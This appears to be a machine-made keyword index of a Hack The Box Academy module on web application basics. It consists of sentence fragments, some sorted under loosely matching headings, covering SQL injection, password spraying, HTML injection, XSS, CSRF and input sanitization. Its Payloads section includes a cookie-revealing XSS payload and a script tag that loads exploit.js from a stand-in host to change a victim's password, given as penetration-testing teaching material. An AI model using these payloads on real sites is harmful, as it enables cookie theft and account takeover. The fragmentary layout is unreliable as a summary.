# HTB Academy Module: 2 Introduction to Web Applications

**Source:** 2_Introduction_to_Web_Applications.txt
**Size:** 92731 chars

## Techniques
- differently. One of the most current and widely used methods for testing web applications is
- webserver to enumerate the technologies the webserver uses and look for exploitable flaws.
- perform a password spraying attack against web portals that use Active Directory for
- password spray can often result in access to sensitive data such as email or even a foothold
- spraying attack against a VPN or email portal.
- [email protected]&roleid=3. What if we can manipulate the roleid
- progress and apply an iterative approach to learning.
- basket" approach since if any of the hosted web applications are vulnerable, the entire
- our search queries correctly. In that case, we could use specific techniques to manipulate the
- web proxy Burp Suite has a decoder/encoder which can be used to convert between various
- This is also useful when we want to utilize front-end vulnerabilities (like XSS) to manipulate
- <form action="action_page.php" method="post">
- end developers may want to use JavaScript code packing or obfuscation to reduce the
- chances of exposing sensitive data through JavaScript code. These techniques may
- standard characters. In case an attacker manages to bypass front end and back end
- automatically. However, it should be noted that WAF solutions can potentially be bypassed,
- password before changing it. Many of these security measures can be bypassed, and
- 405 Method Not The request method is known by the server but has been
- The default method of sending specific arguments to a web page is through GET and POST
- formats for REST include XML, x-www-form-urlencoded, or even raw data. As seen
- REST uses various HTTP methods to perform different actions on the web application:
- Broken Authentication refers to vulnerabilities that allow attackers to bypass
- For example, College Management System 1.2 has a simple Auth Bypass vulnerability that
- bypassed, which would still allow us to upload malicious scripts.
- weak tests to do so, allowing attackers to bypass any checks or filtering put in place and
- It is important to take a hands-on approach to develop our understanding further and apply
- The Web Requests and JavaScript Deobfuscation Academy modules will help build on

## Tools
- web proxy Burp Suite has a decoder/encoder which can be used to convert between various
- CSS defines the style of each HTML element or class between curly brackets {}, within
- we can merely type ctrl + u or view the page source through a web proxy such as Burp
- The following shows an example of requesting a page in a Linux terminal using the cURL
- curl -I https://academy.hackthebox.com
- While this cURL command example shows us the source code of the webpage:
- curl https://academy.hackthebox.com
- extension (i.e. shell.php.jpg). There's even a Metasploit Module that allows us to exploit

## Payloads
- webserver to enumerate the technologies the webserver uses and look for exploitable flaws.
- externally facing host directly exploitable via a known public exploit (such as a vulnerable
- quite prevalent in various types of web applications is SQL injection. This type of vulnerability
- We often find SQL injection vulnerabilities on web applications that use Active Directory for
- SQL injection Obtaining Active Directory usernames and performing a password
- database is compromised (i.e., through a SQL injection vulnerability), the web application
- Another example would be if we cannot find the database after exploiting a vulnerability and
- invulnerable. It could still be exploited by various injection attacks, for example.
- injections or even execute operating system commands via the web application, also known
- as Command Injections.
- modules. As pentesters, we must have the ability to competently identify, exploit, and explain
- attacked and exploited if they do have any vulnerabilities. If a front end vulnerability is
- HTML Injection
- HTML injection occurs when unfiltered user input is displayed on the page. This can either
- Another example of HTML Injection is web page defacing. This consists of injecting new
- If no input sanitization is in place, this is potentially an easy target for HTML Injection and
- To test for HTML Injection, we can simply input a small snippet of HTML code as our
- HTML Injection vulnerabilities can often be utilized to also perform Cross-Site Scripting
- or even their machine. XSS is very similar to HTML Injection in practice. However, XSS
- involves the injection of JavaScript code to perform more advanced attacks on the client-
- In the example we saw for HTML Injection, there was no input sanitization whatsoever.
- to inject the following DOM XSS JavaScript code as a payload, which should show us the
- #"><img src=/ onerror=alert(document.cookie)>
- Once we input our payload and hit ok, we see that an alert window pops up with the cookie
- This payload is accessing the HTML document tree and retrieving the cookie object's value.
- JavaScript payload that automatically changes the victim's password to the value set by
- the attacker. Once the victim views the payload on the vulnerable page (e.g., a malicious
- comment containing the JavaScript CSRF payload), the JavaScript code would execute
- "><script src=//www.example.com/exploit.js></script>
- The exploit.js file would contain the malicious JavaScript code that changes the user's

## Methodology
- Amazon, and online word processors like Google Docs.
- One of the most common procedures is to start by reviewing a web application's front end
- Presentation Consists of UI process components that enable communication with
- Layer correctly processed. Various criteria are checked, such as
- which is executed at the back end server, which processes everything required for the web
- Suppose we have a search function in a web application that mistakenly does not process
- in real-time, accepting and processing user input, and many other potential functionalities.
- JavaScript is also used to automate complex processes and perform HTTP requests to
- processes quickly.
- processed and rendered on the front end. Therefore, it is critical to validate and sanitize user
- Reflected Occurs when user input is displayed on the page after processing (e.g.,
- When the browser processes our input, it will be considered a new DOM, and our
- application's password changing procedure and APIs. The attacker would need to create
- processes and carrying out all of the tasks that make up the entire web application. The back
- Workflow
- request, it is then responsible for routing it to its destination, run any processes needed for
- the webserver processes and routes traffic to are the web application core files.
- and retrieve data from various database types. But first, the database has to be installed and
- Then, we can create a new database with:
- Finally, the web application sends the result back to the user:
- input. The back end components process these requests, perform the necessary functions,
- parameters used within the page for the back end components to process them and respond
- be processed differently. For certain other scenarios, Web APIs may be much quicker and
- processes. For example, a web application may install a plugin of our choosing by executing
- applications and learn more about web application vulnerabilities and exploitation. Finally, to

## Mitigations
- looking to secure their internet-facing (and internal) web applications should undergo
- frequent web application tests and implement secure coding practices at every development
- Insecure When combined with a flaw such as broken access control, this can
- For example, an individual web application may have all of its core functionality secure
- mitigate the impact of vulnerabilities, different components of the web application, such as
- We will later discuss how to secure each component used on the front and back ends. When
- web proxy Burp Suite has a decoder/encoder which can be used to convert between various
- clicking on a web application, but this does not prevent us from viewing the page source as
- Sometimes we may find login credentials, hashes, or other sensitive data hidden in the
- Prevention
- prevent automated tools from locating these types of data.
- Another major aspect of front end security is validating and sanitizing accepted user input. In
- many cases, user input validation and sanitization is carried out on the back end. However,
- processed and rendered on the front end. Therefore, it is critical to validate and sanitize user
- If no input sanitization is in place, this is potentially an easy target for HTML Injection and
- input sanitization in place whatsoever, as the page takes user input and directly displays it:
- In the example we saw for HTML Injection, there was no input sanitization whatsoever.
- always important to filter and sanitize user input on the front end before it reaches the back
- Sanitization Removing special characters and non-standard characters from user
- Validation Ensuring that submitted user input matches the expected format (i.e.,
- Furthermore, it is also important to sanitize displayed output and clear any special/non-
- sanitization and validation filters, it will still not cause any harm on the front end.
- Once we sanitize and/or validate user input and displayed output, we should be able to
- prevent attacks like HTML Injection, XSS, or CSRF. Another solution would be to
- implement a web application firewall (WAF), which should help to prevent injection attempts
- automatically. However, it should be noted that WAF solutions can potentially be bypassed,
- As for CSRF, many modern browsers have built-in anti-CSRF measures, which prevent
- have anti-CSRF measures, including certain HTTP headers and flags that can prevent
- This Cross-Site Request Forgery Prevention Cheat Sheet from OWASP discusses the attack
- and prevention measures in greater detail.

